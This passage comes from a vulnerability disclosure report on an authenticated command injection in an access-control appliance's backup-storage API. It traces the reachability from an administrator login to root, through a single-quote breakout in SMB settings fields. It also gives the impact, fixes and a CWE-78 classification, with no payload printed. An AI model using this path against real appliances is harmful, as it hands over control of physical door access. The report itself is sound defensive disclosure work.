- The extraction path had a measurability problem that the record documents: the debugfs rdump
  extraction loses setuid and setgid bits, and the record compared debugfs ls -l octal modes against the
  extracted tree and restored the modes of the 18 setuid/setgid files it enumerated, 17 of which had
  landed as 0755. That correction restores the image's own modes rather than changing vendor semantics,
  and the dbus launch-helper error it explains is a symptom of the extraction, not of the product.
- The Password carrier is unproven, for the environmental reason given in section 8.
- No persistence test, no lateral-movement test, no destructive command and no denial-of-service test was
  performed. The marker write is the only command executed.
- The image used for the container is not pristine in the strictest sense: the record notes that logs
  from the extraction and chroot stage remain inside it, so a re-verification should rebuild the image or
  use docker diff to distinguish harness residue from product state.

## 10. Reachability and Security Impact

### Reachability - hop by hop

| Hop | Evidence | Type |
|---|---|---|
| 443 to apache to 5000 | 2nAC.conf ProxyPass / with no auth directive; 443 and direct 5000 behave identically | measured |
| PUT /api/v3/login | LoginController.cs:34; 412 on the mandatory-change branch observed | measured |
| Standard post-login password reset | UsersController.cs:275 changeonetimepassword; 210 observed | measured |
| PUT /api/v3/system/eula | [NotAcceptedEulaAllowed] at SystemController.cs:139; 204 observed | measured |
| PUT /api/v3/system/backup/storage | [Roles(Role.Admin)] at BackupAndRestoreController.cs:19 and :70; 200 with session | measured |
| AC to OsServices forwarding | OsServicesHttpClient.cs:18/38/43 attaches X-Security-Token from /var/2n-ac/osservices_token | source plus measured |
| OsServices authorisation | class-level [Authorize] on every controller, zero [AllowAnonymous]; 401 without token | measured |
| TestMount gate | StorageSettingService.cs:61; satisfied by any attacker-controlled SMB server | source plus measured |
| WriteFstabConfig sink | bash -c; marker owned root:root with uid=0(root) | measured |
| Taint reach | three carriers produce three distinct artifacts; gate with constant branch produces none | measured |
| Not an inbound requirement | 5100 is not proxied by apache, and the chain does not touch it directly | measured |

### Reachability - population and position

The affected population is every deployment whose management plane is reachable by the attacker: the
appliance's own firewall serves 80 and 443, and the product is designed to be administered over the
network. The attacker's position is a network client holding an administrator account on the appliance:
the session is a real login rather than a forged or guessed one, and the administrative reach it grants is
the precondition the vector prices as PR:H. There is no adjacent-network requirement in the overall
vector, and no local-access requirement anywhere in the chain - the only local element is the loopback hop
the product performs on its own behalf. The record's reachability section also settles what the chain does
not need: not a direct connection to 5100, not a man-in-the-middle position on the SMB mount, and not the
update channel.

### Reachability - impact in concrete terms

Root on this appliance is control of the plane that administers physical access. The platform's role
model - doors, users, visitors, attendance - describes the objects whose configuration lives in the
database that root can read and write. The appliance also holds the material that makes the rest of the
deployment work: the PostgreSQL 17 data directory, the loopback service token, the SMB credential file
that the sink itself rewrites, the application settings, and the logs. The record's own defense
inventory shows several places where that material is weaker than it should be - a 0644 token, a
world-writable log directory, and settings files that carry credentials in clear - and each of those
becomes reachable the moment the command runs.

The escalation matters because the chain is authenticated: it begins with an administrator session and
ends at uid 0. The vendor's own public records treat administrator-to-root as a privilege crossing:
CVE-2024-47254 is described as insufficient verification of data authenticity leading to root access,
and CVE-2024-47255 as local arbitrary code execution with root permissions. An operator who grants
someone the administrator role has granted configuration authority over an access-control system, not a
shell on its operating system, and this finding collapses that distinction.

Finally, the availability dimension is not theoretical. The sink rewrites /etc/fstab and /root/creds
before the remount that usually fails, and root can stop apache2, the application services or
PostgreSQL. An attacker who wants the appliance to stop managing doors does not need a sophisticated
payload for it.

## 11. Fix Recommendations

1. Remove the shell from WriteFstabConfig. Rewrite the fstab edit with file APIs, write /root/creds with
   File.WriteAllText plus FileRights.ChangeMode to 0600, and if a helper process is genuinely required,
   invoke it through the existing argument-vector CreateProcess with the operands as separate arguments,
   and run that helper under the least privilege the mount operation needs rather than under the root
   service. This eliminates the class rather than filtering it.
2. If the shell must survive one release: move EscapeBashArgument out of its local scope into a shared
   helper, make CreateBashProcess require pre-escaped values or accept a parameter array, and add a
   construction-time assertion that the final script contains no single quote originating from a
   settings field. Fail the request rather than logging the failure.
3. Validate BackupStorageSettings at the field level: Host restricted to a host-and-share shape,
   Username and Password restricted to the CIFS-permitted character set, and an explicit rejection of
   quotes, semicolons, backticks, dollar signs, parentheses, backslashes, ampersands, pipes, angle
   brackets and newlines. Field validation is the layer that would have contained this defect even with
   the shell still in place, and the product already demonstrates the pattern on ProxySettings and
   DateAndTimeSetting.
4. Fix the loopback trust boundary: /var/2n-ac/osservices_token is 0644 root:root, so any local reader
   can impersonate the web tier to the root service. Set it to 0600 and consider SO_PEERCRED, mTLS or a
   per-request HMAC instead of a static bearer value.
5. Harden the log and upgrade directory. /var/2n-ac/logs is world-writable and is collected by root cron
   into an archive that the web tier downloads; make it root-owned and not writable by www-data, move
   the upgrade instruction surface out of it, and make the collector refuse symlinks along the whole
   path rather than only in its temporary directory.
6. Require authentication on the API description: /support/api/v3/swagger.json serves 254 paths and 397
   operations, which is what makes the backup-storage action discoverable without reading the
   application code.
7. Add a regression test at the service level: submit a settings object whose Username contains a single
   quote and assert that no process is spawned or that the request is refused; repeat with the Host and
   Password fields; run it in CI so that a future refactor of the mount service cannot reintroduce string
   concatenation.
8. For operators, until a patch ships: keep the management interface on a trusted network, keep the
   administrator role limited to the operators who need it, and treat unexpected files under
   /var/2n-ac/logs as evidence of command execution rather than as log noise.

## 12. CWE

### CWE - classification rationale

- CWE-78 (Improper Neutralization of Special Elements used in an OS Command) is the class this finding is
  filed under, and the only one. The value arrives in a JSON body, is interpolated into a bash script
  inside single quotes, and is parsed by bash as command text. Every element of the class is present: the
  concatenated command, the shell interpreter, and the quote-context breakout. The sink hands
  request-supplied text to a shell that runs as root, which is the executed defect rather than a
  contributing condition.
- Rejected: CWE-88 (Argument Injection) does not fit, because the value is interpolated into the command
  string rather than appended as an argument word. CWE-20 (Improper Input Validation) is a fair
  description of the missing field validation, but it is a contributing condition rather than the
  executed defect, and labelling this finding as validation failure would understate that the sink hands
  untrusted text to a shell. CWE-269 (Improper Privilege Management) was considered for the
  administrator-to-root crossing and rejected: the behaviour is not an authorisation design flaw but a
  command-injection flaw that happens to run with the service's privileges.

---

Written by the 0day Rubbish Research Team.
